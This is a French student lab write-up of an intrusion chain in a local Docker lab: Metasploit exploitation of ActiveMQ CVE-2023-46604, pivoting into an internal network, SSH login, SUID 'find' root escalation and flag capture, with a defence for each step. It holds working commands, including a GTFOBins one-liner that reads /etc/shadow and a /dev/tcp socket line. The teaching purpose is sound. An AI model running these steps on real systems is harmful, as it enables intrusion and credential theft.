# TP6 — Exploitation & post-exploitation : entrer, pivoter, monter root

**Diego Ducamp — `HE202573`**
**Labo :** chaîne d'intrusion SEED/vulhub en Docker, 2 réseaux : **DMZ** `172.23.0.0/24` (attaquant + service exposé) et **interne** `172.24.0.0/24`. Metasploit tourne dans le conteneur **`tp6-attack` (172.23.0.2)**, sur la DMZ **seulement** — c'est ce qui rend le pivot réel. Tout est local et fictif.

> **Question du jour :** jusqu'où va-t-on avec le premier serveur compromis, et où aurait-on pu l'arrêter ?
> **Trace complète :** [`traces/metasploit-session-complete.log`](traces/metasploit-session-complete.log) · Résumé : [`traces/resultats-cles.txt`](traces/resultats-cles.txt) · Script rejouable : [`master.rc`](master.rc)

---

## Mission 0 — Nommer le service exposé et sa version
`nmap -sV -p 61616,8161 172.23.0.10` → **Apache ActiveMQ OpenWire 5.17.3** (port 61616, hors des 1000 courants). Console `8161` (admin/admin) confirme **5.17.3**.
→ **CVE-2023-46604** : désérialisation OpenWire (RCE non authentifiée), **CVSS 10.0**, au **catalogue CISA KEV**, exploitée par des **rançongiciels** (HelloKitty, TellYouThePass). Module : `exploit/multi/misc/apache_activemq_rce_cve_2023_46604`.

## Mission 1 — Obtenir une session sur le service exposé (RCE)
Module CVE-2023-46604, cible **Linux (target 1)**, payload meterpreter `reverse_tcp`.
**Résultat :** `Meterpreter session 1 opened -> 172.23.0.10`, `getuid` → **root**.
**Mécanisme.** OpenWire **désérialise** un objet client ; une classe Spring fait charger un **XML distant** qui instancie une commande → RCE. **Défense :** patch management, **ne pas exposer 61616**, WAF.

## Mission 2 — Router le réseau interne et le scanner (pivot)
Depuis le conteneur, `172.24.0.5` est **injoignable en direct** (segmentation). La machine compromise est **dual-homed**. `route add 172.24.0.0/24 1` (pivot par la session) puis portscan **par la session** :
```
172.24.0.3:22 OPEN   172.24.0.4:80 OPEN   172.24.0.5:3306 OPEN   172.24.0.6:8080 OPEN
```
**Mécanisme du pivot :** la machine dual-homed a un pied dans les deux réseaux ; une fois root dessus, elle **relaie** vers l'interne. **Défense :** **network segmentation**, deny-by-default entre zones, **bastion dédié**.

## Mission 3 — Entrer sur le serveur interne et énumérer les droits
`ssh_login` vers **172.24.0.3** (par la route), compte fourni **`jump:jump3r!`** → **SSH session 2** (uid=1000). SUID : `find / -perm -4000` *(`traces/suid-list.txt`)* — l'**anomalie** :
```
-rwsr-xr-x 1 root root /usr/bin/find
```
`find` **ne devrait jamais être SUID root**. *(Le mdp faible `jump3r!` est la faille d'accès — parade : creds forts + MFA.)*

## Mission 4 — Devenir root avec le SUID, puis lire la base
`find` SUID s'exécute avec l'**euid root** et sait lancer un programme (`-exec`). GTFOBins :
```
find /etc/hostname -exec /bin/sh -p -c 'id; head -n 3 /etc/shadow' ';'
```
**Résultat :** `uid=1000(jump) ... euid=0(root)` + lecture de `/etc/shadow` → **escalade root réussie**. Puis base interne par le pivot (`mysql_sql`, `root:int3rnal`) :
```
select * from corpdb.secrets  ->  FLAG{deep_dive_db_access}
```
**Défense :** **least privilege**, audit des SUID, `no_new_privs` ; mot de passe DB fort.

## Mission 5 — Prendre le flag du service interne
`172.24.0.6:8080` joignable depuis le serveur interne (où je suis root). Socket bash pur :
```
exec 3<>/dev/tcp/172.24.0.6/8080; cat <&3   ->  FLAG{lateral_movement_success}
```

## Mission 6 — La défense de chaque étape
| Marche | Ce qui l'a permise | Parade | Risque résiduel |
|---|---|---|---|
| RCE ActiveMQ | broker 5.17.3 exposé, désérialisation | **patch** + ne pas exposer 61616 + WAF | 0-day de désérialisation ; segmenter |
| Pivot interne | machine dual-homed, aucun filtrage inter-zones | **segmentation**, deny-by-default, bastion | compte légitime du bastion ; journaliser |
| SSH interne | mdp faible, pas de MFA | **strong creds + MFA**, fail2ban | phishing / clés volées |
| Escalade root | bit SUID sur `find` | **least privilege**, audit SUID, `no_new_privs` | noyau, capabilities, cron |

**Réponse à la question du jour :** avec un seul service exposé **non patché et dual-homed**, l'attaquant est allé jusqu'à **root sur l'interne + 2 flags**. On l'aurait arrêté à **n'importe quelle marche** — surtout par la **segmentation** et le **patch**.

---

📂 Session Metasploit complète + résultats clés + liste SUID : [`traces/`](traces/)
